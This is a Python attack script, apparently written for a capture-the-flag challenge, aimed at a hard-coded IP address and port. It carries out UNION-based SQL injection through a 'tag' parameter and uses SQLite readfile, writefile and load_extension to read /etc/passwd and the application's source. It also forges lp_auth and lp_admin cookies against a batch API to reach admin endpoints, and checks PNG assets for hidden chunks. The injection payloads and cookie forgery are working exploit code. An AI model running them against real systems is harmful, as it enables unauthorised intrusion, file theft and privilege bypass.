# -*- coding: utf-8 -*-
"""t85: 多假设并行 —— (A) sqlite 文件读函数 (B) batch+lp_auth (C) PNG 文本 chunk"""
import re, json, struct, zlib, time
import requests

BASE = "http://110.42.47.164:32092"
S = requests.Session()
S.headers.update({"User-Agent": "Mozilla/5.0", "Connection": "close"})

def raw(path, method="GET", cookie=None, data=None, jsonbody=None, extra=None, timeout=20, params=None):
    h = {}
    if cookie: h["Cookie"] = cookie
    if extra: h.update(extra)
    for i in range(3):
        try:
            r = S.request(method, BASE + path, headers=h, data=data, json=jsonbody, params=params, timeout=timeout)
            return r
        except Exception as e:
            if i == 2:
                return None
            time.sleep(0.7)

def sqli(expr):
    """在 tag 页 UNION 里求值 expr，返回第一行第一列(href) 或 None"""
    payload = "and 1=2 union select %s,0x4D4B,3,4,5,6-- -" % expr
    r = raw("/", params={"tag": payload})
    if not r: return "REQ_FAIL"
    if "Fatal error" in r.text or "Warning" in r.text:
        m = re.search(r'(Fatal error|Warning)[^<]{0,300}', r.text)
        return "ERR: " + (m.group(0) if m else "?")[:260]
    m = re.search(r'<a href="/\?p=([^"]*)"', r.text)
    return m.group(1) if m else "(no row)"

print("=== A. sqlite 文件读/扩展函数 ===")
tests = [
    ("readfile(/etc/passwd)", "readfile(0x2f6574632f706173737764)"),
    ("readfile(/app/src/index.php)", "readfile(0x2f6170702f7372632f696e6465782e706870)"),
    ("load_extension", "load_extension(0x2f746d702f782e736f)"),
    ("sqlite_compileoption(ENABLE_LOAD_EXTENSION)", "sqlite_compileoption(0x454e41424c455f4c4f41445f455854454e53494f4e)"),
    ("writefile", "writefile(0x2f746d702f612c0x4141)"),
    ("sqlite_version", "sqlite_version()"),
    ("hex(sqlite_source_id)", "hex(sqlite_source_id())"),
    ("total_changes", "total_changes()"),
    ("last_insert_rowid", "last_insert_rowid()"),
]
for name, e in tests:
    print("  %-45s -> %s" % (name, sqli(e)))

print("\n=== A2. 函数存在性探测（不存在会报 no such function）===")
for fn in ["readfile", "writefile", "load_extension", "edit", "fts3_tokenizer",
           "sqlite_compileoption_get", "regexp", "md5", "sha1", "hex", "char"]:
    print("  %-22s -> %s" % (fn, sqli("%s(1)" % fn)))

print("\n=== B. batch + lp_auth cookie ===")
ADM = "/lp-json/lp/v2/admin/options"
STA = "/lp-json/lp/v2/admin/stats"
bodies = [
    ("单条 admin/options", {"requests": [{"path": ADM}]}),
    ("单条 admin/stats", {"requests": [{"path": STA}]}),
    ("ADM 在 slot1 (带 bad)", {"requests": [{"path": "bad"}, {"path": ADM}]}),
    ("bad,P,ADM", {"requests": [{"path": "bad"}, {"path": "/lp-json/lp/v2/ping"}, {"path": ADM}]}),
]
cookies = [None, "lp_auth=1", "lp_auth=1; lp_admin=1", "lp_auth=1; PHPSESSID=x"]
for cn, b in bodies:
    for ck in cookies:
        r = raw("/lp-json/lp/v2/batch", method="POST", jsonbody=b, cookie=ck)
        if not r:
            print("  %-22s cookie=%-28s FAIL" % (cn, ck)); continue
        txt = r.text[:400].replace("\n", " ")
        print("  %-22s cookie=%-28s %d %s" % (cn, str(ck), r.status_code, txt))

print("\n=== C. PNG 文本 chunk 提取 ===")
import os
for fn in ["assets/assets_globe.png", "assets/assets_logo.png",
           "assets/assets_mascot.png", "assets/assets_sponsor.png"]:
    if not os.path.exists(fn):
        continue
    data = open(fn, "rb").read()
    pos = 8
    print("\n-- %s (%d bytes)" % (fn, len(data)))
    while pos < len(data) - 8:
        ln = struct.unpack(">I", data[pos:pos+4])[0]
        typ = data[pos+4:pos+8]
        try:
            t = typ.decode("ascii")
        except Exception:
            break
        chunk = data[pos+8:pos+8+ln]
        if t in ("tEXt", "zTXt", "iTXt", "eXIf"):
            print("   [%s] len=%d %r" % (t, ln, chunk[:400]))
        elif t not in ("IDAT", "IHDR", "IEND", "PLTE", "tRNS", "gAMA", "cHRM", "sRGB", "bKGD", "pHYs", "sBIT", "hIST"):
            print("   [%s] len=%d" % (t, ln))
        pos += 12 + ln

print("\n=== D. 图片尾随数据 (PNG 后附加) ===")
for fn in ["assets/assets_globe.png", "assets/assets_logo.png",
           "assets/assets_mascot.png", "assets/assets_sponsor.png"]:
    if not os.path.exists(fn): continue
    d = open(fn, "rb").read()
    i = d.rfind(b"IEND")
    if i >= 0:
        tail = d[i+8:]
        print("  %-28s IEND@end=%d tail=%d bytes %r" % (fn, i, len(tail), tail[:120]))
